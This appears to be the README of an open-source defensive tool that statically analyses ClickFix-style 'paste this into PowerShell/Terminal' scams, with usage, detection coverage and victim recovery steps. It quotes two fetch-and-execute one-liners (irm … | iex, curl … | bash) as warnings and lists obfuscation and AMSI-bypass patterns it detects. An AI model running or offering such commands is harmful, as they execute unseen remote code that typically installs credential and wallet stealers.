# Quarantine Terminal

[Versión en español](README.md) · [Open the site](https://kevinperlaza.github.io/terminal-cuarentena/?lang=en)

Did a web page ask you to open PowerShell **as administrator**, or the Mac Terminal, and paste something like this?

```
irm site.com/install | iex
curl -fsSL site.com/install.sh | bash
```

**Don't run it.** That line downloads a script from the internet and runs it immediately, without showing you what it does. It's the trick behind fake Windows/Office activators and fake "human verification" pages (*ClickFix*), which usually install password, cookie and crypto-wallet stealers.

This tool does the opposite: it **downloads the content as data, never runs it**, and explains what it tries to do.

## Two ways to use it

### 1. In the browser (nothing to install)

Open **https://kevinperlaza.github.io/terminal-cuarentena/?lang=en** and paste the command, the script, or the HTML source of the suspicious page. It tells you **in plain words** what it tries to do and **what to do** if you already ran it.

The analysis runs **inside your browser** with [Pyodide](https://pyodide.org) (Python compiled to WebAssembly), served from this repository. Nothing is uploaded anywhere and the site loads nothing from third parties.

Limitation: the browser can't download the command's URL for you (sites block that). Use the terminal version for that.

### 2. In the terminal (downloads the URL and follows the stages)

Requires Python 3.10+. No dependencies. The terminal interface is in Spanish.

```
python safe_terminal.py "irm site.com/install | iex"
```

| Command | What it does |
|---|---|
| *any command with a URL* | Extracts the URL and downloads it as data, posing as PowerShell |
| `compare <url>` | Downloads as PowerShell and as a browser. If the server serves different content, that's a strong sign of a scam |
| `page <url>` | Downloads the page as a browser and finds the command it copies to your clipboard (ClickFix) |
| `follow <n>` | Downloads URL number *n* from the last analysis (next stage) |
| `analyze <file>` / `paste` | Analyzes a local file / a pasted script |

Samples are stored in `cuarentena/<hash>/` with an inert `.quarantine` extension, plus `informe.md` and `meta.json`.

## What it detects

Hidden layers (Base64, `-EncodedCommand`, Gzip, `[char]` arrays, reversed text, single-byte XOR), text obfuscation (``i`e`x``, `'i'+'ex'`, `-f`, `$env:ComSpec[4,15,25]`), ClickFix pages, Defender exclusions and AMSI bypasses, elevation, persistence, browser/wallet/Discord/Telegram theft, webhooks, macOS stealers (`curl | bash`, fake password dialogs, Keychain access, LaunchAgents), VBScript/JScript/HTA/batch tricks. Indicators are shown **defanged** (`hxxps://domain[.]com`).

## Limits

- **Static analysis**: it shows what the script *tries* to do, not what it does when run. A clean result **does not guarantee** it is safe.
- When the terminal downloads something, the server sees your IP (it honors `HTTPS_PROXY`).
- If the script downloads an `.exe`, **don't open it**: look up its SHA-256 on VirusTotal.

## If you already ran it

1. Disconnect the computer from the internet.
2. Run a Microsoft Defender **Offline** scan (on a Mac, check `~/Library/LaunchAgents`).
3. **From another device**, change your passwords, sign out of every session and turn on two-factor authentication.
4. If you had crypto wallets, move the funds to a new wallet.

## Contributing

Detection rules live in [`reglas.json`](reglas.json), with texts in Spanish and English: **you don't need Python to add one**. See [CONTRIBUTING.md](CONTRIBUTING.md) (in Spanish). **Never upload real malware**: share hashes or MalwareBazaar/VirusTotal links.

License: MIT. For educational and defensive use.
